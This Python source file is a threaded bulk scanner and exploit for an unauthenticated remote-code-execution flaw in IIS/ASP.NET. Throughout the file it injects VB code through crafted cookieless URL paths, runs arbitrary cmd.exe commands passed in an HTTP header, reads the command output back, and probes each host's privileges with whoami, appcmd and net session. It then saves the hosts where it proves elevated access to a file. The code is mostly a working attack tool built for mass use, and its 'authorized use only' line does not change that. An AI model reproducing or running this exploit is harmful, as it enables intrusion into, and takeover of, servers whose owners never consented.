#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
NemesIIS Bulk Scanner - CVE-2026-142748 (English, threaded)
===========================================================

Mass-scans a list of IIS / ASP.NET Framework sites for CVE-2026-142748
(unauth RCE), then PROVES the privileges the exploited worker really has.
Only hosts that are BOTH vulnerable AND proven-privileged are appended to
vulnnew.txt - one URL per line, written (and flushed) the moment they
are confirmed.

Accuracy design (why the previous false positives are gone):
  * every execution gets a FRESH %TEMP%\o (deleted before running) and a
    random end token echoed into it by the same cmd instance - the read
    step can never accept stale output from an earlier command;
  * privilege verdict is behavioural proof, not a string match:
      - HIGH/SYSTEM integrity level (whoami /groups, line-based), AND
      - at least one real privileged operation succeeded:
          IIS      appcmd list vdir
          NET      net session
          WRITE    write/delete in %windir%\Temp
    Anything short of that is reported as [~] and NOT saved.

Usage (no arguments needed):

    python NemesIIS-CVE-2026-142748-bulk.py

It asks for the path of a .txt file with one target per line, e.g.

    http://192.0.2.10
    https://app.example.com
    intranet.local:8080

Privilege gate:
  * SYSTEM  - System Mandatory Level (S-1-16-16384)
  * ADMIN   - High Mandatory Level (S-1-16-12288)
  * IMPERSONATE - SeImpersonatePrivilege / SeAssignPrimaryTokenPrivilege
    enabled (local privilege-escalation capability)
Any of these counts as "has privileges" and is saved.

Authorized use only - run this solely against systems you own or have
explicit written permission to test.
"""

import argparse
import os
import re
import socket
import ssl
import sys
import threading
import time
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlsplit

# --------------------------------------------------------------------------
# Constants
# --------------------------------------------------------------------------

LS = "\u2028"
LQ = "\u201c"
RQ = "\u201d"

RCE_PREFIX = "NEMESIIS-RCE:"
END_MARKER = "NEMESIIS-END"
OUT_FILE = "o"
ERR_FILE = "e"

CMD_HEADER = "X-C"
TOKEN_HEADER = "X-NT"

MAX_SEGMENT_DEFAULT = 260
DOTS_DEFAULT = 8
PATHINFO_PAD = "s" * 42
PATHINFO_QUERY = "?x"

WINSXS_PREFIX = "Windows/WinSxS/"
WINSXS_FILE_DEFAULT = os.path.join(
    os.path.dirname(os.path.abspath(__file__)), "winsxs.txt")

WINSXS_FALLBACK = [
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",
]

_SAFE = frozenset(
    "abcdefghijklmnopqrstuvwxyz"
    "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    "0123456789"
    "-._~!$'()*+,;=:@&"
)

# One command, three answers: identity, integrity level, escalation
# privileges. findstr evaluates multiple patterns as OR.
PRIV_CMD = (
    "whoami"
    " & whoami /groups"
    " & whoami /priv"
    ' & (("%windir%\\system32\\inetsrv\\appcmd.exe" list vdir >nul 2>&1'
    ' && echo APPGOD=YES) || echo APPGOD=NO)'
    ' & ((net session >nul 2>&1 && echo NETSESS=YES) || echo NETSESS=NO)'
    ' & ((echo x > "%windir%\\Temp\\.ncv" 2>nul'
    ' && del "%windir%\\Temp\\.ncv" >nul 2>&1 && echo WTEST=YES)'
    ' || echo WTEST=NO)'
)


# --------------------------------------------------------------------------
# Colors
# --------------------------------------------------------------------------

def _enable_ansi_on_windows():
    if os.name != "nt":
        return
    try:
        import ctypes
        kernel32 = ctypes.windll.kernel32
        kernel32.SetConsoleMode(kernel32.GetStdHandle(-11), 7)
    except (AttributeError, OSError):
        pass


USE_COLOR = sys.stdout.isatty()


def set_color(enabled):
    global USE_COLOR
    USE_COLOR = enabled


class _C:
    RESET = "\x1b[0m"
    BOLD = "\x1b[1m"
    DIM = "\x1b[2m"
    RED = "\x1b[91m"
    GREEN = "\x1b[92m"
    YELLOW = "\x1b[93m"
    CYAN = "\x1b[96m"
    MAGENTA = "\x1b[95m"
    GREY = "\x1b[90m"


def colorize(text, *codes):
    if not USE_COLOR:
        return str(text)
    return "".join(codes) + str(text) + _C.RESET


PRINT_LOCK = threading.Lock()


def emit(*parts):
    """Thread-safe, line-atomic printing."""
    with PRINT_LOCK:
        print(" ".join(str(p) for p in parts), flush=True)


def info(msg=""):
    emit(colorize("[*]", _C.CYAN), msg)


def good(msg=""):
    emit(colorize("[+]", _C.GREEN, _C.BOLD), msg)


def bad(msg=""):
    emit(colorize("[-]", _C.RED, _C.BOLD), msg)


def warn(msg=""):
    emit(colorize("[!]", _C.YELLOW, _C.BOLD), msg)


BANNER = (
    "================================================================\n"
    "  NemesIIS Bulk Scanner - CVE-2026-142748\n"
    "  Threaded mass scan  |  privileged hits -> vuln.txt\n"
    "  Authorized use only\n"
    "================================================================"
)


# --------------------------------------------------------------------------
# Encoding / payload
# --------------------------------------------------------------------------

def pct(text):
    out = []
    for ch in text:
        if ch in _SAFE:
            out.append(ch)
        else:
            for byte in ch.encode("utf-8"):
                out.append("%%%02X" % byte)
    return "".join(out)


def payload_text(kind):
    head = ":" + RQ + ",1)"
    if kind == "check":
        body = [
            "Dim r=HttpContext.Current.Response",
            "r.Write(" + LQ + RCE_PREFIX + RQ
            + " & HttpContext.Current.Request.Headers(" + LQ + TOKEN_HEADER + RQ + ")"
            + " & " + LQ + ":" + RQ
            + " & System.Environment.MachineName)",
            "r.End",
        ]
    elif kind == "spawn":
        body = [
            "Diagnostics.Process.Start(New Diagnostics.ProcessStartInfo("
            + LQ + "cmd" + RQ
            + ",HttpContext.Current.Request.Headers(" + LQ + CMD_HEADER + RQ + "))"
            + "With{.UseShellExecute=False}).WaitForExit()",
        ]
    elif kind == "read":
        body = [
            "Dim r=HttpContext.Current.Response",
            "Dim t=System.IO.Path.GetTempPath",
            "r.WriteFile(t & " + LQ + OUT_FILE + RQ + ")",
            "r.WriteFile(t & " + LQ + ERR_FILE + RQ + ")",
            "r.End",
        ]
    else:
        raise ValueError(kind)
    return LS.join([head, "#If P=0", "End Sub", "Shared Sub New", *body,
                    "End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf"])


CHECK_BODY = payload_text("check")
SPAWN_BODY = payload_text("spawn")
READ_BODY = payload_text("read")


# --------------------------------------------------------------------------
# Path building
# --------------------------------------------------------------------------

def _cookieless_path(base_path, segment, suffix, pathinfo_depth):
    return (base_path.rstrip("/") + "/(X(A))/" + pct(segment) + suffix
            + "/" + PATHINFO_PAD + "/..?" + "\\.." * pathinfo_depth
            + PATHINFO_QUERY)


def build_path_universal(target_rel, base_path, body, nonce,
                         dots=DOTS_DEFAULT, max_segment=MAX_SEGMENT_DEFAULT):
    segment = body + LS + "'" + nonce
    if len(segment) > (max_segment or MAX_SEGMENT_DEFAULT):
        raise ValueError("payload segment too long: %d" % len(segment))
    components = target_rel.split("/")
    pathinfo_depth = 1 + dots + len(components) + 1
    return _cookieless_path(base_path, segment,
                            "/..." * dots + "/" + target_rel, pathinfo_depth)


def build_path_page_cookieless(page, base_path, body, nonce,
                               max_segment=MAX_SEGMENT_DEFAULT):
    segment = body + LS + "'" + nonce
    if len(segment) > (max_segment or MAX_SEGMENT_DEFAULT):
        raise ValueError("payload segment too long: %d" % len(segment))
    parts = page.strip("/").split("/")
    pathinfo_depth = 1 + 1 + len(parts) + 1
    return _cookieless_path(base_path, segment,
                            "/..." + "/" + "/".join(parts), pathinfo_depth)


def load_candidates(page, winsxs_file=None):
    if page:
        return [""]
    names = None
    try:
        with open(winsxs_file or WINSXS_FILE_DEFAULT, "r", encoding="utf-8") as fh:
            names = [ln.split("#", 1)[0].strip() for ln in fh]
            names = [n for n in names if n]
    except OSError:
        names = None
    names = names or list(WINSXS_FALLBACK)
    out = []
    for entry in names:
        entry = entry.replace("\\", "/")
        if entry.startswith(WINSXS_PREFIX) or "/" in entry:
            out.append(entry)
        else:
            out.append(WINSXS_PREFIX + entry + "/default.aspx")
    return out


# --------------------------------------------------------------------------
# HTTP
# --------------------------------------------------------------------------

class NetError(Exception):
    pass


def _connect(host, port, timeout):
    try:
        return socket.create_connection((host, port), timeout=timeout)
    except socket.gaierror as exc:
        raise NetError("DNS failed: %s" % exc)
    except socket.timeout:
        raise NetError("connect timeout")
    except ConnectionRefusedError:
        raise NetError("connection refused")
    except OSError as exc:
        raise NetError("connect error: %s" % exc)


def _recv_all(sock, timeout):
    sock.settimeout(timeout)
    chunks = []
    while True:
        try:
            data = sock.recv(65536)
        except (socket.timeout, OSError):
            break
        if not data:
            break
        chunks.append(data)
    return b"".join(chunks)


def _dechunk(body):
    out, rest = [], body
    while rest:
        line, _, rest = rest.partition(b"\r\n")
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            return body
        if size == 0:
            return b"".join(out)
        out.append(rest[:size])
        rest = rest[size + 2:]
    return b"".join(out)


def http_get(target, path, headers, timeout):
    """Raw-socket GET. TLS verification is skipped (SSL warnings ignored)."""
    parts = urlsplit(target)
    tls = parts.scheme == "https"
    host = parts.hostname
    port = parts.port or (443 if tls else 80)

    lines = [
        "GET " + path + " HTTP/1.1",
        "Host: " + parts.netloc,
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
        "Accept: */*",
        "Accept-Encoding: identity",
        "Connection: close",
    ]
    for name, value in (headers or {}).items():
        lines.append("%s: %s" % (name, value))
    request = ("\r\n".join(lines) + "\r\n\r\n").encode("ascii")

    conn = _connect(host, port, timeout)
    try:
        if tls:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            try:
                conn = ctx.wrap_socket(conn, server_hostname=host)
            except ssl.SSLError as exc:
                raise NetError("TLS error: %s" % exc)
        conn.settimeout(timeout)
        try:
            conn.sendall(request)
        except OSError as exc:
            raise NetError("send error: %s" % exc)
        raw = _recv_all(conn, timeout)
    finally:
        try:
            conn.close()
        except OSError:
            pass

    head, _, body = raw.partition(b"\r\n\r\n")
    if b"transfer-encoding: chunked" in head.lower():
        body = _dechunk(body)
    status = head.split(b"\r\n", 1)[0].decode("latin-1") if head else "(no response)"
    return status, body


def decode_console(data):
    for enc in ("utf-8", "cp437", "cp1252", "latin-1"):
        try:
            return data.decode(enc)
        except UnicodeDecodeError:
            continue
    return data.decode("latin-1", "replace")


# --------------------------------------------------------------------------
# One request helper / one command helper
# --------------------------------------------------------------------------

class Cfg:
    def __init__(self, timeout=8.0, base_path="/", dots=DOTS_DEFAULT,
                 max_segment=MAX_SEGMENT_DEFAULT, page=None,
                 read_retries=3, read_delay=0.25, targets=None):
        self.timeout = timeout
        self.base_path = base_path
        self.dots = dots
        self.max_segment = max_segment
        self.page = page
        self.read_retries = read_retries
        self.read_delay = read_delay
        self.targets = targets or [""]


def send(cfg, target, rel, nonce, headers, body):
    if cfg.page:
        path = build_path_page_cookieless(cfg.page, cfg.base_path, body, nonce,
                                          max_segment=cfg.max_segment)
    else:
        path = build_path_universal(rel, cfg.base_path, body, nonce,
                                    dots=cfg.dots, max_segment=cfg.max_segment)
    return http_get(target, path, headers, cfg.timeout)


def _build_cmdline(command, token):
    """Fresh staging files + a per-request random end token.
    The token is echoed into %TEMP%\\o by the very same cmd instance, so
    output can only be accepted when it belongs to THIS execution."""
    return ("/c (del %TEMP%\\" + OUT_FILE + " %TEMP%\\" + ERR_FILE + " 2>nul)"
            + " & (" + command + ")"
            + " > %TEMP%\\" + OUT_FILE + " 2> %TEMP%\\" + ERR_FILE
            + " & echo " + token + ">>%TEMP%\\" + OUT_FILE)


def run_cmd(cfg, target, rel, command):
    """spawn + read. Returns (ok, stdout, stderr, status, body).
    Output is only accepted when the random token of this execution is
    present - stale %TEMP% data can never leak into a verdict."""
    token = "NEM-" + uuid.uuid4().hex[:12].upper()
    cmdline = _build_cmdline(command, token)
    status1, payload1 = send(cfg, target, rel, uuid.uuid4().hex[:8],
                             {CMD_HEADER: cmdline}, SPAWN_BODY)

    if " 200 " not in status1 and " 500 " not in status1:
        return False, "", "", status1, decode_console(payload1)

    status2, text2 = "(no read attempt)", ""
    for _ in range(max(0, cfg.read_retries)):
        status2, payload2 = send(cfg, target, rel, uuid.uuid4().hex[:8], {}, READ_BODY)
        text2 = decode_console(payload2)
        if token in text2:
            out, _, rest = text2.partition(token)
            return True, out.rstrip("\r\n"), rest.strip("\r\n"), status2, text2
        if " 200 " not in status2:
            break
        time.sleep(cfg.read_delay)
    return False, "", "", status2, text2


# --------------------------------------------------------------------------
# Per-host scan
# --------------------------------------------------------------------------

def scan_host(url, cfg):
    """Returns a result dict: state in {privileged, vuln, no, error}."""
    t0 = time.time()
    res = {"url": url, "state": "no", "machine": "", "user": "", "level": "",
           "tags": [], "status": "", "msg": "", "elapsed": 0.0}

    token = uuid.uuid4().hex
    counts = {}
    landing_rel = None
    last_status = ""

    for rel in cfg.targets:
        try:
            status, payload = send(cfg, url, rel, uuid.uuid4().hex[:8],
                                   {TOKEN_HEADER: token}, CHECK_BODY)
        except NetError as exc:
            res.update(state="error", msg=str(exc), elapsed=time.time() - t0)
            return res

        text = payload.decode("latin-1", "replace")
        last_status = status
        counts[status] = counts.get(status, 0) + 1

        marker = RCE_PREFIX + token + ":"
        if marker in text:
            name = re.split(r"[\s<>&\"']", text.split(marker, 1)[1], 1)[0]
            res["machine"] = name or "(unknown)"
            landing_rel = rel
            break

    res["elapsed"] = time.time() - t0
    if landing_rel is None:
        top = max(counts, key=counts.get) if counts else last_status
        res.update(state="no", status=top)
        return res

    # --- privilege stage: behavioural proof only ---
    ok, out, err, status, body = run_cmd(cfg, url, landing_rel, PRIV_CMD)
    res["status"] = status
    res["elapsed"] = time.time() - t0

    if not ok:
        res["state"] = "vuln"
        res["msg"] = "privilege probe gave no verified output"
        return res

    lines = [ln.strip() for ln in out.splitlines() if ln.strip()]
    res["user"] = lines[0] if lines else "(unknown)"

    il = "NONE"
    if re.search(r"(?m)^.*S-1-16-16384.*$", out):
        il = "SYSTEM"
    elif re.search(r"(?m)^.*S-1-16-12288.*$", out):
        il = "HIGH"

    def proof(name):
        return re.search(r"(?m)^%s=YES\s*$" % name, out) is not None

    proofs = [tag for chk, tag in (("APPGOD", "IIS"), ("NETSESS", "NET"),
                                   ("WTEST", "WRITE")) if proof(chk)]

    imp = False
    for ln in out.splitlines():
        if ("SeImpersonatePrivilege" in ln or "SeAssignPrimaryTokenPrivilege" in ln) \
                and "Enabled" in ln and "Disabled" not in ln:
            imp = True

    tags = []
    if il in ("SYSTEM", "HIGH"):
        tags.append(il)
    tags.extend(proofs)
    if imp:
        tags.append("IMPERSONATE")
    res["tags"] = tags
    res["level"] = "+".join(tags) if tags else "NONE"

    if il in ("SYSTEM", "HIGH") and proofs:
        res["state"] = "privileged"
    else:
        res["state"] = "vuln"          # not proven -> never saved
        res["msg"] = "level=%s proofs=%s" % (il, ",".join(proofs) or "-")
    return res


# --------------------------------------------------------------------------
# Input handling / output saving
# --------------------------------------------------------------------------

def normalize_target(raw):
    raw = raw.strip().strip('"').strip("'")
    if not raw:
        return None
    if not re.match(r"^https?://", raw, re.I):
        raw = "http://" + raw
    parts = urlsplit(raw)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        return None
    return raw.rstrip("/")


def load_hosts(path):
    with open(path, "r", encoding="utf-8", errors="replace") as fh:
        entries = fh.read().splitlines()
    seen, hosts = set(), []
    for line in entries:
        line = line.split("#", 1)[0].strip()
        url = normalize_target(line)
        if not url or url in seen:
            continue
        seen.add(url)
        hosts.append(url)
    return hosts


def _ask_list_path():
    while True:
        try:
            raw = input(colorize("[?]", _C.CYAN, _C.BOLD)
                        + " Path to sites list (.txt): ").strip().strip('"').strip("'")
        except (EOFError, KeyboardInterrupt):
            print()
            return None
        if not raw:
            warn("Enter a file path.")
            continue
        path = os.path.expanduser(raw)
        if os.path.isfile(path):
            return path
        warn("File not found: %s" % path)


# --------------------------------------------------------------------------
# Main
# --------------------------------------------------------------------------

def build_parser():
    p = argparse.ArgumentParser(
        prog="NemesIIS-CVE-2026-142748-bulk.py",
        description="CVE-2026-142748 threaded bulk scanner. Run with no "
                    "arguments: it asks for the sites list, scans in "
                    "parallel and appends privileged vulnerable hosts to "
                    "vuln.txt line by line.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="example:\n  python NemesIIS-CVE-2026-142748-bulk.py\n")
    p.add_argument("--threads", type=int, default=15,
                   help="parallel hosts, default 15")
    p.add_argument("--timeout", type=float, default=8.0,
                   help="per-request timeout seconds, default 8")
    p.add_argument("--out", default="vulnnew.txt",
                   help="output file for proven privileged hits, default vulnnew.txt")
    p.add_argument("--page", metavar="PATH",
                   help="use a known VB-compilable page instead of WinSxS "
                        "enumeration (faster: one request per host), e.g. /v.aspx")
    p.add_argument("--winsxs-file", metavar="PATH",
                   help="custom WinSxS candidate list (default winsxs.txt "
                        "next to this script)")
    p.add_argument("--base-path", default="/",
                   help="application virtual directory, default /")
    p.add_argument("--dots", type=int, default=DOTS_DEFAULT,
                   help="'...' segment count, default %d" % DOTS_DEFAULT)
    p.add_argument("--no-color", action="store_true", help="disable colors")
    return p


def main(argv=None):
    args = build_parser().parse_args(argv)
    set_color(not args.no_color)
    _enable_ansi_on_windows()
    emit(colorize(BANNER, _C.CYAN, _C.BOLD))
    emit()

    path = _ask_list_path()
    if not path:
        warn("No list selected - bye.")
        return 130

    try:
        hosts = load_hosts(path)
    except OSError as exc:
        bad("Cannot read list: %s" % exc)
        return 1

    if not hosts:
        bad("No valid http(s) targets found in %s" % path)
        return 1

    out_path = os.path.abspath(args.out)
    existing = set()
    try:
        with open(out_path, "r", encoding="utf-8") as fh:
            existing = {ln.strip() for ln in fh if ln.strip()}
    except OSError:
        pass

    cfg = Cfg(timeout=args.timeout, base_path=args.base_path, dots=args.dots,
              page=args.page, targets=load_candidates(args.page, args.winsxs_file))

    info("List      : %s (%d unique target%s)"
         % (path, len(hosts), "" if len(hosts) == 1 else "s"))
    info("Threads   : %d" % max(1, args.threads))
    info("Technique : %s" % ("page-cookieless (%s)" % args.page
                             if args.page else "universal WinSxS"))
    info("Output    : %s (privileged hits only)" % out_path)
    emit()

    total = len(hosts)
    done = 0
    stats = {"privileged": 0, "vuln": 0, "no": 0, "error": 0, "saved": 0}
    started = time.time()

    out_lock = threading.Lock()
    out_fh = open(out_path, "a", encoding="utf-8")

    def save(url):
        """Append + flush immediately, one line per privileged hit."""
        with out_lock:
            if url in existing:
                return False
            out_fh.write(url + "\n")
            out_fh.flush()
            existing.add(url)
            return True

    def report(res):
        nonlocal done
        with PRINT_LOCK:
            done += 1
            prefix = colorize("[%d/%d]" % (done, total), _C.GREY)
            url = colorize(res["url"], _C.CYAN)
            el = colorize("(%.1fs)" % res["elapsed"], _C.GREY)
            state = res["state"]

            if state == "error":
                stats["error"] += 1
                print(prefix, colorize("[-]", _C.YELLOW), url,
                      colorize(res["msg"], _C.YELLOW), flush=True)
                return

            if state == "no":
                stats["no"] += 1
                print(prefix, colorize("[-]", _C.RED), url,
                      colorize(res["status"], _C.RED), el, flush=True)
                return

            if state == "vuln":
                stats["vuln"] += 1
                print(prefix, colorize("[~]", _C.YELLOW), url,
                      colorize("vulnerable, privileges NOT proven", _C.YELLOW),
                      colorize(res["msg"], _C.GREY),
                      colorize("user=%s" % (res["user"] or "?"), _C.GREY),
                      el, flush=True)
                return

            # privileged
            level = res["level"]
            if "SYSTEM" in res["tags"] or "HIGH" in res["tags"]:
                lvl_col = _C.GREEN, _C.BOLD
            else:
                lvl_col = _C.YELLOW, _C.BOLD
            print(prefix, colorize("[+]", _C.GREEN, _C.BOLD), url,
                  colorize(level, *lvl_col),
                  colorize("machine=%s" % res["machine"], _C.GREY),
                  colorize("user=%s" % (res["user"] or "?"), _C.GREY),
                  el, flush=True)

        stats["privileged"] += 1
        if save(res["url"]):
            stats["saved"] += 1
            emit("      " + colorize("saved -> %s" % out_path,
                                     _C.GREEN, _C.DIM))

    interrupted = False
    pool = ThreadPoolExecutor(max_workers=max(1, args.threads))
    futures = {pool.submit(scan_host, h, cfg): h for h in hosts}
    try:
        for fut in as_completed(futures):
            try:
                report(fut.result())
            except Exception as exc:
                url = futures[fut]
                report({"url": url, "state": "error", "msg": "internal: %r" % (exc,),
                        "elapsed": 0.0})
    except KeyboardInterrupt:
        interrupted = True
        warn("Interrupted - partial results stay in %s" % out_path)
    finally:
        pool.shutdown(wait=False, cancel_futures=True)
    try:
        out_fh.close()
    except OSError:
        pass

    elapsed = time.time() - started
    emit()
    emit(colorize("----------------------------------------------------------------",
                  _C.CYAN))
    emit(colorize("Summary", _C.CYAN, _C.BOLD))
    emit("  scanned        : %d/%d" % (done, total))
    emit("  privileged [+] : %d  %s"
         % (stats["privileged"], colorize("(new saves: %d)" % stats["saved"], _C.GREEN)))
    emit("  vulnerable [~] : %d  (no confirmed privileges - not saved)" % stats["vuln"])
    emit("  clean      [-] : %d" % stats["no"])
    emit("  errors     [!] : %d" % stats["error"])
    emit("  elapsed        : %.1fs  %s" % (elapsed, "(interrupted)" if interrupted else ""))
    emit("  saved to       : %s" % colorize(out_path, _C.GREEN, _C.BOLD))
    emit(colorize("----------------------------------------------------------------",
                  _C.CYAN))
    return 0 if not interrupted else 130


if __name__ == "__main__":
    sys.exit(main())
